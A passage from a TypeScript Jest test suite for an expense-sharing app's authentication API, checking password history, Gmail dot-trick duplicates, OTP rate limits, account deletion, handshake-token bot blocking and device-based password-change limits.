        expect(reuseChgP2Attempt.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

        // Cycle 3: Direct change to P_Chg4 (pushes pwd out of last 3 history)
        const pChg4 = 'PChg4#GmailSecret2026!';
        const chg4Res = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pChg3,
          newPassword: pChg4,
          confirmPassword: pChg4,
        });
        expect(chg4Res.status).toBe(200);
        const failChgOldP3 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg3 });
        expect(failChgOldP3.status).toBe(401);
        const succChgNewP4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg4 });
        expect(succChgNewP4.status).toBe(200);

        // Cycle 4: Direct change back to initial password pwd on 4th cycle -> MUST SUCCEED (HTTP 200)!
        const chgCycle4Res = await request(server).post('/api/auth/change-password').set('x-bypass-cooldown', 'true').send({
          userId: uidA,
          username: userA,
          email: emailDotted,
          oldPassword: pChg4,
          newPassword: pwd,
          confirmPassword: pwd,
        });
        expect(chgCycle4Res.status).toBe(200);
        expect(chgCycle4Res.body.success).toBe(true);

        const failChgOldP4 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pChg4 });
        expect(failChgOldP4.status).toBe(401);
        const succChgResurrectedP1 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: emailDotted, password: pwd });
        expect(succChgResurrectedP1.status).toBe(200);
      });

      // 7. Rate-Limit 60-Second Cooldown Dot-Bypass Attempt
      it('Scenario 7: Enforces strict 60s OTP cooldown across Gmail dot permutations to prevent spam-bot bypassing', async () => {
        const sfx = `${Date.now().toString().slice(-6)}sc7`;
        const userA = `user_rl_${sfx}`;
        const emailNormal = `safe.limit.${sfx}@gmail.com`;
        const emailPermuted = `s.a.f.e.l.i.m.i.t.${sfx}@gmail.com`;

        const regA = await request(server).post('/api/auth/register-init').send({
          username: userA,
          email: emailNormal,
          password: pwd,
          name: 'Rate Limit User',
        });
        const uidA = regA.body.user.id;

        // 1st request to safe.limit@gmail.com -> Allowed (200 OK)
        await request(server).post('/api/test/reset');
        const req1 = await request(server).post('/api/auth/send-verification-otp').send({
          email: emailNormal,
          userId: uidA,
        });
        expect(req1.body.success).toBe(true);

        // 2nd immediate request to s.a.f.e.l.i.m.i.t@gmail.com -> Blocked by 60s cooldown!
        const req2 = await request(server).post('/api/auth/send-verification-otp').send({
          email: emailPermuted,
          userId: uidA,
        });
        expect(req2.body.success).toBe(false);
        expect(req2.body.remainingSeconds).toBeGreaterThan(0);
      });
    });

    describe('24. Symmetrical 4-Way Cross-Origin Email Reuse & Complete Isolation Matrix (Online & Sub-Accounts)', () => {
      const runIsolationWayTest = async (
        wayName: string,
        originA: 'ONLINE' | 'SUB_ACCOUNT',
        originB: 'ONLINE' | 'SUB_ACCOUNT',
        walletCashA: number
      ) => {
        const sfx = `${Date.now().toString().slice(-6)}_${Math.random().toString(36).slice(2, 6)}`;
        const pwd = 'TestPass#123!2026';
        const email1 = `iso_e1_${sfx}@gmail.com`;
        const email2 = `iso_e2_${sfx}@gmail.com`;
        const userA = `iso_ua_${sfx}`;
        const userB = `iso_ub_${sfx}`;

        // Step 1: Create Account A (Online or Sub-Account)
        let idA = '';
        if (originA === 'ONLINE') {
          const regA = await request(server).post('/api/auth/register-init').send({
            username: userA,
            email: email1,
            password: pwd,
            name: `User A (${wayName})`,
          });
          expect([200, 201]).toContain(regA.status);
          idA = regA.body.user.id;
        } else {
          // Sub-Account in Accounts List
          idA = `acc_iso_a_${sfx}`;
          const syncInitA = await request(server).post('/api/sync/accounts').send({
            userId: `parent_owner_${sfx}`,
            accounts: [
              { id: idA, name: `Sub A (${wayName})`, username: userA, email: email1, password: pwd, mode: 'ONLINE', emailVerified: true },
            ],
          });
          expect(syncInitA.status).toBe(200);
          const matchedSubA = Array.isArray(syncInitA.body?.accounts)
            ? syncInitA.body.accounts.find((a: any) => a?.username === userA)
            : null;
          if (matchedSubA?.id) idA = matchedSubA.id;
        }
        await verifyTestUserOtp(email1, idA);

        const senderUsernameIso = `sender_${sfx}`;
        const senderEmailIso = `sender_${sfx}@gmail.com`;
        const regSenderIso = await request(server).post('/api/auth/register-init').send({
          username: senderUsernameIso,
          email: senderEmailIso,
          password: pwd,
          name: 'Sender Notif',
        });
        const senderIdIso = regSenderIso.body?.user?.id || `usr_sender_${sfx}`;
        await verifyTestUserOtp(senderEmailIso, senderIdIso);
        await ensureFriends({ id: senderIdIso, username: senderUsernameIso }, { id: idA, username: userA });

        // Step 2: Seed Contacts, Transactions, Wallet Cash & Notifications for User A
        const contactsA = [
          { id: `c_iso_1_${sfx}`, name: 'Partner One', netBalance: 120 },
          { id: `c_iso_2_${sfx}`, name: 'Partner Two', netBalance: -50 },
        ];
        const txsA = [
          {
            id: `tx_iso_1_${sfx}`,
            contactName: 'Partner One',
            signedAmount: 120,
            originalAmount: 120,
            originalCurrency: 'USD',
            category: 'General',
            date: new Date().toISOString(),
            flowType: 'THEY_GAVE_YOU',
            mode: 'ONLINE',
            status: 'CONFIRMED',
          },
          {
            id: `tx_iso_2_${sfx}`,
            contactName: 'Partner Two',
            signedAmount: -50,
            originalAmount: 50,
            originalCurrency: 'USD',
            category: 'Food & Dining',
            date: new Date().toISOString(),
            flowType: 'YOU_PAID_THEM',
            mode: 'ONLINE',
            status: 'CONFIRMED',
          },
        ];

        const syncA = await request(server).post('/api/sync/backup').send({
          userId: idA,
          mode: 'ONLINE',
          contacts: contactsA,
          transactions: txsA,
          walletCash: walletCashA,
          currency: 'USD',
        });
        expect(syncA.status).toBe(200);

        const syncWalletA = await request(server).post('/api/test/seed-wallet-cash').send({
          userId: idA,
          mode: 'ONLINE',
          walletCash: walletCashA,
          currency: 'USD',
        });
        expect(syncWalletA.status).toBe(200);

        // Send a transaction notification to User A
        const incomingNotifRes = await request(server)
          .post('/api/transactions/create-online')
          .set('x-forwarded-for', '198.51.100.140')
          .send({
            senderUserId: senderIdIso,
            senderUsername: senderUsernameIso,
            senderName: 'Sender Notif',
            targetUsername: userA,
            transaction: {
              id: `tx_incoming_notif_${sfx}`,
              contactName: `@${userA}`,
              signedAmount: 75,
              originalAmount: 75,
              originalCurrency: 'USD',
              category: 'General',
              date: new Date().toISOString(),
              flowType: 'THEY_GAVE_YOU',
              isDirectCashflow: false,
              mode: 'ONLINE',
            },
          });
        expect(incomingNotifRes.status).toBe(200);

        // Verify User A notifications are present
        const notifsAInitial = await request(server).get('/api/notifications').query({ username: userA, userId: idA });
        expect(notifsAInitial.status).toBe(200);
        expect(Array.isArray(notifsAInitial.body.notifications)).toBe(true);
        expect(notifsAInitial.body.notifications.length).toBeGreaterThanOrEqual(1);

        // Step 3: User A changes email from Email 1 to Email 2
        const sendChangeA = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: idA,
            currentEmail: email1,
            newEmail: email2,
            username: userA,
            isUnverified: true,
          });
        expect(sendChangeA.status).toBe(200);
        const otpA = (await fetchTestOtp(email2, sendChangeA.body?.code)) || (await fetchTestOtp(email1));
        expect(otpA).toBeTruthy();

        const verChangeA = await request(server).post('/api/auth/verify-email-change').send({
          userId: idA,
          otp: otpA,
          currentEmail: email1,
          newEmail: email2,
          username: userA,
        });
        expect(verChangeA.status).toBe(200);
        expect(verChangeA.body.user.email.toLowerCase()).toBe(email2.toLowerCase());

        // Step 4: User B registers using the vacated, freed Email 1
        let idB = '';
        if (originB === 'ONLINE') {
          const regB = await request(server).post('/api/auth/register-init').send({
            username: userB,
            email: email1,
            password: pwd,
            name: `User B (${wayName})`,
          });
          expect([200, 201]).toContain(regB.status);
          expect(regB.body.user.email.toLowerCase()).toBe(email1.toLowerCase());
          idB = regB.body.user.id;
        } else {
          // Sub-Account in Accounts List
          idB = `acc_iso_b_${sfx}`;
          const syncInitB = await request(server).post('/api/sync/accounts').send({
            userId: `parent_owner_b_${sfx}`,
            accounts: [
              { id: idB, name: `Sub B (${wayName})`, username: userB, email: email1, password: pwd, mode: 'ONLINE', emailVerified: false },
            ],
          });
          expect(syncInitB.status).toBe(200);
          const matchedSubB = Array.isArray(syncInitB.body?.accounts)
            ? syncInitB.body.accounts.find((a: any) => a?.username === userB)
            : null;
          if (matchedSubB?.id) idB = matchedSubB.id;
        }

        // Distinct IDs guaranteed
        expect(idB).not.toBe(idA);

        // Step 5: Verify USER B Identity & Total Isolation
        // 5a. Login as User B using freed Email 1 -> MUST authenticate as User B, NEVER User A!
        const logB = await request(server).post('/api/auth/login').send({ identifier: email1, password: pwd });
        expect(logB.status).toBe(200);
        expect(logB.body.user.id).toBe(idB);
        expect(logB.body.user.username).toBe(userB);
        expect(logB.body.user.email.toLowerCase()).toBe(email1.toLowerCase());

        // 5b. Check User B in ONLINE mode
        const restoreB = await request(server).post('/api/sync/restore').send({
          userId: idB,
          mode: 'ONLINE',
        });
        expect(restoreB.status).toBe(200);
        const bContacts = restoreB.body.contacts || [];
        const bTxs = restoreB.body.transactions || [];
        const bWalletCash = restoreB.body.walletCash || 0;

        // 5c. Check User B server notifications
        const notifsB = await request(server).get('/api/notifications').query({ username: userB, userId: idB });
        expect(notifsB.status).toBe(200);
        const bNotifs = notifsB.body.notifications || [];

        expect(bContacts.length).toBe(0);
        expect(bTxs.length).toBe(0);
        expect(bWalletCash).toBe(0);
        expect(bNotifs.length).toBe(0);

        // Step 6: Verify USER A Identity & 100% Data Preservation
        // 6a. Login as User A using new Email 2 -> MUST authenticate as User A
        const logA = await request(server).post('/api/auth/login').send({ identifier: email2, password: pwd });
        expect(logA.status).toBe(200);
        expect(logA.body.user.id).toBe(idA);
        expect(logA.body.user.username).toBe(userA);
        expect(logA.body.user.email.toLowerCase()).toBe(email2.toLowerCase());

        // 6b. Check User A data retention in restore
        const restoreA = await request(server).post('/api/sync/restore').send({
          userId: idA,
          mode: 'ONLINE',
        });
        expect(restoreA.status).toBe(200);
        const aContacts = restoreA.body.contacts || [];
        const aTxs = restoreA.body.transactions || [];
        const aWalletCash = restoreA.body.walletCash || 0;

        // 6c. Check User A notifications retention
        const notifsA = await request(server).get('/api/notifications').query({ username: userA, userId: idA });
        expect(notifsA.status).toBe(200);
        const aNotifs = notifsA.body.notifications || [];

        expect(aContacts.length).toBeGreaterThanOrEqual(2);
        expect(aTxs.length).toBeGreaterThanOrEqual(2);
        expect(aWalletCash).toBe(walletCashA);
        expect(aNotifs.length).toBeGreaterThanOrEqual(1);

        // Verify the specific incoming notification still belongs exclusively to User A
        const hasIncomingNotifA = aNotifs.some(
          (n: any) => n.transactionId === `tx_incoming_notif_${sfx}` || (n.meta && n.meta.counterUsername === `sender_${sfx}`)
        );
        expect(hasIncomingNotifA).toBe(true);
      };

      it('WAY 1: Online (User A) -> Online (User B) Complete Data & Notification Isolation', async () => {
        await runIsolationWayTest('WAY 1', 'ONLINE', 'ONLINE', 250);
      });

      it('WAY 2: Sub-Account (User A) -> Sub-Account (User B) Complete Data & Notification Isolation', async () => {
        await runIsolationWayTest('WAY 2', 'SUB_ACCOUNT', 'SUB_ACCOUNT', 180);
      });

      it('WAY 3: Online (User A) -> Sub-Account (User B) Complete Data & Notification Isolation', async () => {
        await runIsolationWayTest('WAY 3', 'ONLINE', 'SUB_ACCOUNT', 300);
      });

      it('WAY 4: Sub-Account (User A) -> Online (User B) Complete Data & Notification Isolation', async () => {
        await runIsolationWayTest('WAY 4', 'SUB_ACCOUNT', 'ONLINE', 420);
      });
    });

    describe('25: Zero-Zombie Account Purge & Absolute Post-Deletion Availability Invariants', () => {
      const zSfx = `zz_${Date.now()}`;
      const uA = `del_u_a_${zSfx}`;
      const eA = `del_e_a_${zSfx}@fairshare-test.org`;
      const uB = `del_u_b_${zSfx}`;
      const eB = `del_e_b_${zSfx}@fairshare-test.org`;
      const pwd = 'TestPass#2026!Str0ng';

      it('25.1: Single user deletion immediately frees username and email in check-availability (taken: false) & allows instant re-registration', async () => {
        const regRes = await request(server).post('/api/auth/register-init').send({
          username: uA,
          email: eA,
          password: pwd,
          name: 'Deletable User A',
        });
        expect([200, 201]).toContain(regRes.status);
        const userIdA = regRes.body?.user?.id;

        const availBefore = await request(server).post('/api/auth/check-availability').send({
          username: uA,
          email: eA,
        });
        expect(availBefore.status).toBe(200);
        expect(availBefore.body.usernameTaken).toBe(true);
        expect(availBefore.body.emailTaken).toBe(true);

        const delRes = await request(server).post('/api/auth/delete-account').send({
          userId: userIdA,
          username: uA,
          email: eA,
        });
        expect(delRes.status).toBe(200);
        expect(delRes.body.success).toBe(true);

        const availAfter = await request(server).post('/api/auth/check-availability').send({
          username: uA,
          email: eA,
        });
        expect(availAfter.status).toBe(200);
        expect(availAfter.body.usernameTaken).toBe(false);
        expect(availAfter.body.emailTaken).toBe(false);

        const reRegRes = await request(server).post('/api/auth/register-init').send({
          username: uA,
          email: eA,
          password: pwd,
          name: 'Re-registered User A',
        });
        expect([200, 201]).toContain(reRegRes.status);
        expect(reRegRes.body.success).toBe(true);
      });

      it('25.2: Full server account purge (/api/auth/delete-all-accounts) renders 100% of previous usernames and emails instantly available', async () => {
        const regB = await request(server).post('/api/auth/register-init').send({
          username: uB,
          email: eB,
          password: pwd,
          name: 'Deletable User B',
        });
        expect([200, 201]).toContain(regB.status);

        const purgeRes = await request(server).post('/api/auth/delete-all-accounts');
        expect(purgeRes.status).toBe(200);
        expect(purgeRes.body.success).toBe(true);

        const availA = await request(server).post('/api/auth/check-availability').send({
          username: uA,
          email: eA,
        });
        expect(availA.status).toBe(200);
        expect(availA.body.usernameTaken).toBe(false);
        expect(availA.body.emailTaken).toBe(false);

        const availB = await request(server).post('/api/auth/check-availability').send({
          username: uB,
          email: eB,
        });
        expect(availB.status).toBe(200);
        expect(availB.body.usernameTaken).toBe(false);
        expect(availB.body.emailTaken).toBe(false);

        const reRegB = await request(server).post('/api/auth/register-init').send({
          username: uB,
          email: eB,
          password: pwd,
          name: 'Fresh User B',
        });
        expect([200, 201]).toContain(reRegB.status);
        expect(reRegB.body.success).toBe(true);

        const reRegA = await request(server).post('/api/auth/register-init').send({
          username: uA,
          email: eA,
          password: pwd,
          name: 'Fresh User A',
        });
        expect([200, 201]).toContain(reRegA.status);
        expect(reRegA.body.success).toBe(true);
      });

      it('25.3: Zero zombie state across dual directories and pending caches', async () => {
        const chk = await request(server).post('/api/auth/check-availability').send({
          username: `unregistered_u_${Date.now()}`,
          email: `unregistered_e_${Date.now()}@fairshare-test.org`,
        });
        expect(chk.status).toBe(200);
        expect(chk.body.usernameTaken).toBe(false);
        expect(chk.body.emailTaken).toBe(false);
      });

      afterAll(async () => {
        try {
          await request(server).post('/api/auth/delete-account').send({ username: uA, email: eA });
          await request(server).post('/api/auth/delete-account').send({ username: uB, email: eB });
        } catch {}
        try {
          const usersRes = await request(server).get('/api/users/list');
          const currentUsers = usersRes.body?.users || [];
          if (!currentUsers.some((u: any) => u.username === testUserA.username)) {
            const ra = await request(server).post('/api/auth/register-init').send(testUserA);
            testUserA.id = ra.body?.user?.id || testUserA.id;
            await verifyTestUserOtp(testUserA.email, testUserA.id);
          }
          if (!currentUsers.some((u: any) => u.username === testUserB.username)) {
            const rb = await request(server).post('/api/auth/register-init').send(testUserB);
            testUserB.id = rb.body?.user?.id || testUserB.id;
            await verifyTestUserOtp(testUserB.email, testUserB.id);
          }
          await ensureFriends(testUserA, testUserB);
        } catch {}
      });
    });

    // =========================================================================
    // 26. حزمة فحوصات تذكرة الجلسة اللحظية (Handshake Token) والتحقق من البريد عند التسجيل فقط
    // =========================================================================
    describe('26. Handshake Session Token & Registration Submit Email Verification Invariants Suite', () => {
      let testHandshakeToken = '';

      it('26.1: Blocks naked bot probe without handshake token with HTTP 403 Forbidden', async () => {
        const botRes = await request(server)
          .post('/api/auth/check-availability')
          .set('User-Agent', 'Python-Bot-Probe/1.0')
          .send({ username: 'probe_test_user' });

        expect(botRes.status).toBe(403);
        expect(botRes.body?.botBlocked).toBe(true);
        expect(String(botRes.body?.error)).toContain('التحقق البشري');
      });

      it('26.2: Blocks forged or tampered handshake token with HTTP 403 Forbidden', async () => {
        const forgedRes = await request(server)
          .post('/api/auth/check-availability')
          .set('x-registration-session-token', 'fs_hs_fake_tampered_attacker_token_999')
          .send({ username: 'attacker_test' });

        expect(forgedRes.status).toBe(403);
        expect(forgedRes.body?.botBlocked).toBe(true);
      });

      it('26.3: Issues fresh signed handshake token via GET /api/auth/handshake with 10-minute validity', async () => {
        const hsRes = await request(server).get('/api/auth/handshake');
        expect(hsRes.status).toBe(200);
        expect(hsRes.body?.success).toBe(true);
        expect(hsRes.body?.token).toMatch(/^fs_hs_/);
        expect(hsRes.body?.expiresAt).toBeGreaterThan(Date.now());
        testHandshakeToken = hsRes.body.token;
      });

      it('26.4: Accepts legitimate check-availability with valid handshake token (HTTP 200 OK)', async () => {
        const hsRes = await request(server).get('/api/auth/handshake');
        testHandshakeToken = hsRes.body?.token || '';
        const uniqueCandidate = `user_${Date.now().toString(36)}`;
        const validCheckRes = await request(server)
          .post('/api/auth/check-availability')
          .set('x-registration-session-token', testHandshakeToken)
          .send({ username: uniqueCandidate });

        expect(validCheckRes.status).toBe(200);
        expect(validCheckRes.body?.serverVerified).toBe(true);
        expect(validCheckRes.body?.usernameTaken).toBe(false);
      });

      it('26.5: Enforces session quota limit of max 25 checks per handshake token and blocks on 26th (HTTP 403)', async () => {
        const hsRes = await request(server).get('/api/auth/handshake');
        expect(hsRes.status).toBe(200);
        const quotaToken = hsRes.body?.token;
        expect(quotaToken).toBeTruthy();

        for (let i = 0; i < 25; i++) {
          const okRes = await request(server)
            .post('/api/auth/check-availability')
            .set('x-registration-session-token', quotaToken)
            .send({ username: `quota_check_${i}` });
          expect(okRes.status).toBe(200);
        }

        const blocked26th = await request(server)
          .post('/api/auth/check-availability')
          .set('x-registration-session-token', quotaToken)
          .send({ username: 'quota_check_25' });
        expect(blocked26th.status).toBe(403);
        expect(blocked26th.body?.limitExceeded).toBe(true);
      });

      it('26.6: Reissuing fresh handshake token on page reload restores full check quota', async () => {
        const reloadHs = await request(server).get('/api/auth/handshake');
        expect(reloadHs.status).toBe(200);
        expect(reloadHs.body?.token).toBeTruthy();
        expect(reloadHs.body.token).not.toBe(testHandshakeToken);

        const freshCheck = await request(server)
          .post('/api/auth/check-availability')
          .set('x-registration-session-token', reloadHs.body.token)
          .send({ username: 'test_refresh_ok' });

        expect(freshCheck.status).toBe(200);
        expect(freshCheck.body?.serverVerified).toBe(true);
      });

      it('26.7: Duplicate email registration is strictly caught upon submission with HTTP 409 Conflict', async () => {
        const existingEmail = `submit_exist_${Date.now().toString(36)}@gmail.com`;
        const existingUsername = `submit_u_${Date.now().toString(36)}`;

        const create1 = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'First User',
            username: existingUsername,
            email: existingEmail,
            password: 'Password123!',
          });
        expect([200, 201]).toContain(create1.status);

        const duplicateAttempt = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'Second User Attacker',
            username: `attacker_new_${Date.now().toString(36)}`,
            email: existingEmail,
            password: 'Password123!',
          });

        expect(duplicateAttempt.status).toBe(409);
        expect(duplicateAttempt.body?.success).toBe(false);
        expect(String(duplicateAttempt.body?.error)).toMatch(/موجود|مسجل|already/i);

        try {
          const uid = create1.body?.user?.id;
          await request(server).post('/api/auth/delete-account').send({ userId: uid, username: existingUsername, email: existingEmail });
        } catch {}
      });

      it('26.8: Gmail Canonical dot-trick duplicate collision is strictly caught upon submission (HTTP 409)', async () => {
        const baseEmail = `dot_submit_${Date.now().toString(36)}@gmail.com`;
        const baseUsername = `dot_sub_${Date.now().toString(36)}`;

        const regBase = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'Base Dot User',
            username: baseUsername,
            email: baseEmail,
            password: 'Password123!',
          });
        expect([200, 201]).toContain(regBase.status);

        const [localP, domP] = baseEmail.split('@');
        const dottedVariant = `${localP.slice(0, 4)}.${localP.slice(4)}@${domP}`;

        const dottedAttempt = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'Third User Dot Trick',
            username: `dot_user_${Date.now().toString(36)}`,
            email: dottedVariant,
            password: 'Password123!',
          });

        expect(dottedAttempt.status).toBe(409);
        expect(dottedAttempt.body?.success).toBe(false);

        try {
          const uid = regBase.body?.user?.id;
          await request(server).post('/api/auth/delete-account').send({ userId: uid, username: baseUsername, email: baseEmail });
        } catch {}
      });

      it('26.9: Disposable / temporary throwaway email domain is rejected upon submission (HTTP 400/403)', async () => {
        const tempmailAttempt = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'Tempmail User',
            username: `temp_user_${Date.now().toString(36)}`,
            email: 'fake_throwaway@tempmail.com',
            password: 'Password123!',
          });

        expect([400, 403]).toContain(tempmailAttempt.status);
        expect(tempmailAttempt.body?.success).toBe(false);
      });

      it('26.10: Valid unique registration upon submission initiates OTP verification cycle (HTTP 200/201)', async () => {
        const cleanUniqueEmail = `legit_submit_${Date.now().toString(36)}@gmail.com`;
        const cleanUniqueUsername = `legit_sub_${Date.now().toString(36)}`;

        const validRegAttempt = await request(server)
          .post('/api/auth/register-init')
          .set('x-fairshare-test', 'true')
          .send({
            name: 'Legit New User',
            username: cleanUniqueUsername,
            email: cleanUniqueEmail,
            password: 'Password123!',
          });

        expect([200, 201]).toContain(validRegAttempt.status);
        expect(validRegAttempt.body?.success).toBe(true);

        try {
          const uid = validRegAttempt.body?.user?.id;
          await request(server).post('/api/auth/delete-account').send({ userId: uid, username: cleanUniqueUsername, email: cleanUniqueEmail });
        } catch {}
      });
    });

  describe('27. OTP Rate Limits & Password Change Device Trust Limits', () => {
    it('27.1: Enforces 60s cooldown on immediate OTP resend without bypass header', async () => {
      const tsOtp = Date.now();
      const uEmail = `otp_lim_${tsOtp}@gmail.com`;
      const uName = `otp_lim_${tsOtp}`;

      const regRes = await request(server)
        .post('/api/auth/register-init')
        .set('x-fairshare-test', 'true')
        .send({
          name: 'OTP Lim User',
          username: uName,
          email: uEmail,
          password: 'Password#2026!',
        });
      expect([200, 201]).toContain(regRes.status);
      const uid = regRes.body.user.id;

      const firstOtp = await request(server)
        .post('/api/auth/send-verify-email-otp')
        .send({ userId: uid, email: uEmail, username: uName });
      expect(firstOtp.status).toBe(200);
      expect(firstOtp.body.success).toBe(true);

      const secondOtpImmediate = await request(server)
        .post('/api/auth/send-verify-email-otp')
        .send({ userId: uid, email: uEmail, username: uName });
      expect(secondOtpImmediate.status).toBe(200);
      expect(secondOtpImmediate.body.success).toBe(false);
      expect(secondOtpImmediate.body.rateLimitExceeded).toBe(true);
      expect(secondOtpImmediate.body.remainingSeconds).toBeGreaterThan(0);

      try {
        await request(server).post('/api/auth/delete-account').send({ userId: uid, username: uName, email: uEmail });
      } catch {}
    });

    it('27.2: Trusted origin device allows max 3 password changes in 24h and blocks 4th with HTTP 429', async () => {
      const tsPw = Date.now();
      const uEmail = `pw_trust_${tsPw}@gmail.com`;
      const uName = `pw_trust_${tsPw}`;
      const originUa = 'Mozilla/5.0 (Windows NT 10.0) Chrome/124.0.0.0 Safari/537.36';
      const originIp = '203.0.113.10';

      const regRes = await request(server)
        .post('/api/auth/register-init')
        .set('x-fairshare-test', 'true')
        .set('x-forwarded-for', originIp)
        .set('user-agent', originUa)
        .set('x-device-id', 'origin_dev_1')
        .send({
          name: 'Trusted Pw User',
          username: uName,
          email: uEmail,
          password: 'PwTrust#0001!',
        });
      expect([200, 201]).toContain(regRes.status);
      const uid = regRes.body.user.id;

      // Change 1, 2, 3 succeed from same origin device/IP/browser
      const c1 = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', originIp)
        .set('user-agent', originUa)
        .set('x-device-id', 'origin_dev_1')
        .send({ userId: uid, oldPassword: 'PwTrust#0001!', newPassword: 'PwTrust#0002!', confirmPassword: 'PwTrust#0002!' });
      expect(c1.status).toBe(200);

      const c2 = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', originIp)
        .set('user-agent', originUa)
        .set('x-device-id', 'origin_dev_1')
        .send({ userId: uid, oldPassword: 'PwTrust#0002!', newPassword: 'PwTrust#0003!', confirmPassword: 'PwTrust#0003!' });
      expect(c2.status).toBe(200);

      const c3 = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', originIp)
        .set('user-agent', originUa)
        .set('x-device-id', 'origin_dev_1')
        .send({ userId: uid, oldPassword: 'PwTrust#0003!', newPassword: 'PwTrust#0004!', confirmPassword: 'PwTrust#0004!' });
      expect(c3.status).toBe(200);

      // Change 4 within 24h MUST fail with HTTP 429
      const c4 = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', originIp)
        .set('user-agent', originUa)
        .set('x-device-id', 'origin_dev_1')
        .send({ userId: uid, oldPassword: 'PwTrust#0004!', newPassword: 'PwTrust#0005!', confirmPassword: 'PwTrust#0005!' });
      expect(c4.status).toBe(429);
      expect(c4.body.rateLimitExceeded).toBe(true);

      try {
        await request(server).post('/api/auth/delete-account').send({ userId: uid, username: uName, email: uEmail });
      } catch {}
    });

    it('27.3: New browser or new IP allows ONLY 1 password change in 48 hours and blocks 2nd (both direct and OTP reset) with HTTP 429', async () => {
      const tsNew = Date.now();
      const uEmail = `pw_newdev_${tsNew}@gmail.com`;
      const uName = `pw_newdev_${tsNew}`;
      const originUa = 'Mozilla/5.0 (Windows NT 10.0) Chrome/124.0.0.0 Safari/537.36';
      const newBrowserUa = 'Mozilla/5.0 (Macintosh; Intel Mac OS X) Firefox/126.0';

      // Register from Origin IP + Chrome
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .set('x-fairshare-test', 'true')
        .set('x-forwarded-for', '198.51.100.1')
        .set('user-agent', originUa)
        .set('x-device-id', 'orig_browser_1')
        .send({
          name: 'New Browser Guard User',
          username: uName,
          email: uEmail,
          password: 'NewGuard#0001!',
        });
      expect([200, 201]).toContain(regRes.status);
      const uid = regRes.body.user.id;

      // Verify email so OTP reset path can also be tested
      const verSend = await request(server)
        .post('/api/auth/send-verify-email-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: uid, email: uEmail, username: uName });
      const verCode = await fetchTestOtp(uEmail, verSend.body?.code);
      await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ userId: uid, email: uEmail, otp: verCode });

      // Sign in from a NEW IP & NEW Browser (Firefox)
      const newLogin = await request(server)
        .post('/api/auth/login')
        .set('x-forwarded-for', '198.51.100.77')
        .set('user-agent', newBrowserUa)
        .set('x-device-id', 'new_browser_2')
        .send({ identifier: uName, password: 'NewGuard#0001!' });
      expect(newLogin.status).toBe(200);

      // 1st password change from new browser/IP SUCCEEDS
      const firstNewChange = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', '198.51.100.77')
        .set('user-agent', newBrowserUa)
        .set('x-device-id', 'new_browser_2')
        .send({ userId: uid, oldPassword: 'NewGuard#0001!', newPassword: 'NewGuard#0002!', confirmPassword: 'NewGuard#0002!' });
      expect(firstNewChange.status).toBe(200);

      // 2nd password change within 48h from new browser/IP MUST FAIL (HTTP 429)
      const secondNewChange = await request(server)
        .post('/api/auth/change-password')
        .set('x-forwarded-for', '198.51.100.77')
        .set('user-agent', newBrowserUa)
        .set('x-device-id', 'new_browser_2')
        .send({ userId: uid, oldPassword: 'NewGuard#0002!', newPassword: 'NewGuard#0003!', confirmPassword: 'NewGuard#0003!' });
      expect(secondNewChange.status).toBe(429);
      expect(secondNewChange.body.newDevicePasswordLimitExceeded).toBe(true);
      expect(String(secondNewChange.body.error)).toMatch(/تم استنفاذ الحد المسموح|Password change limit reached/i);

      // Even trying via Forgot/Reset Password OTP from another new IP within 48h MUST FAIL (HTTP 429)
      const resetSend = await request(server)
        .post('/api/auth/send-reset-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ email: uEmail, userId: uid });
      const resetOtp = await fetchTestOtp(uEmail, resetSend.body?.code);
      const resetAttempt = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .set('x-forwarded-for', '198.51.100.99')
        .set('user-agent', newBrowserUa)
        .set('x-device-id', 'new_browser_3')
        .send({
          email: uEmail,
          userId: uid,
          otp: resetOtp,
          newPassword: 'NewGuard#0004!',
          confirmPassword: 'NewGuard#0004!',
        });
      expect(resetAttempt.status).toBe(429);
      expect(resetAttempt.body.newDevicePasswordLimitExceeded).toBe(true);

      try {
        await request(server).post('/api/auth/delete-account').send({ userId: uid, username: uName, email: uEmail });
      } catch {}
    });

    it('27.4: Enforces hourly OTP cap (max 5 OTPs per hour) even across distinct completed actions', async () => {
      const tsHr = Date.now();
      const uName = `otp_hr_${tsHr}`;
      const emails = Array.from({ length: 7 }, (_, i) => `otp_hr_${i}_${tsHr}@gmail.com`);

      const regRes = await request(server)
        .post('/api/auth/register-init')
        .set('x-fairshare-test', 'true')
        .send({
          name: 'OTP Hourly Guard',
          username: uName,
          email: emails[0],
          password: 'Hourly#Pass2026!',
        });
      expect([200, 201]).toContain(regRes.status);
      const uid = regRes.body.user.id;

      // 5 completed email-change hops consume 5 OTPs within the hour (each completed hop clears short cooldown)
      for (let i = 0; i < 5; i++) {
        const sRes = await request(server)
          .post('/api/auth/send-email-change-otp')
          .send({
            userId: uid,
            currentEmail: emails[i],
            newEmail: emails[i + 1],
            username: uName,
            isUnverified: i === 0,
          });
        expect(sRes.status).toBe(200);
        expect(sRes.body.success).toBe(true);

